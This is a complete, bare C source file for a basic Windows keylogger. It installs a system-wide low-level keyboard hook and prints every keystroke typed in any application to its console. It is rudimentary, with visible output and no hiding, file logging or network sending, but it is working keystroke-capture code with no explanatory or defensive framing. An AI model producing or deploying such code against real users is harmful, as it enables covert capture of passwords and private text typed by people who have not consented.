#include <windows.h>
#include <stdio.h>

LRESULT CALLBACK hook_proc(int code, WPARAM wParam, LPARAM lParam)
{
	//Log Keyboard Events
	KBDLLHOOKSTRUCT* pkey = (KBDLLHOOKSTRUCT*) lParam;
	if (wParam == WM_KEYDOWN)
	{
		switch (pkey->vkCode)
		{
		case VK_BACK:
			printf("(BACKSPACE)");
			break;
		case VK_RETURN:
			printf("(ENTER)");
			break;
		case VK_SPACE:
			printf("( )");
			break;
		case VK_LSHIFT:
			printf("(SHIFT)");
			break;

		default:
			printf("%c", pkey->vkCode);
			break;
		}
	}
	return CallNextHookEx(NULL, code, wParam, lParam);

}

int main()
{
	HHOOK hook = SetWindowsHookExA(WH_KEYBOARD_LL, hook_proc, NULL, 0);
	if (hook == NULL) {
		printf("Hook wasnt installed!\n");
}
else
{
	 printf("Hook was installed\n");
}

	// Start the message loop
	MSG msg;
	while (GetMessage(&msg, NULL, 0, 0) != 0)
	{
		TranslateMessage(&msg);
		DispatchMessage(&msg);
	}
}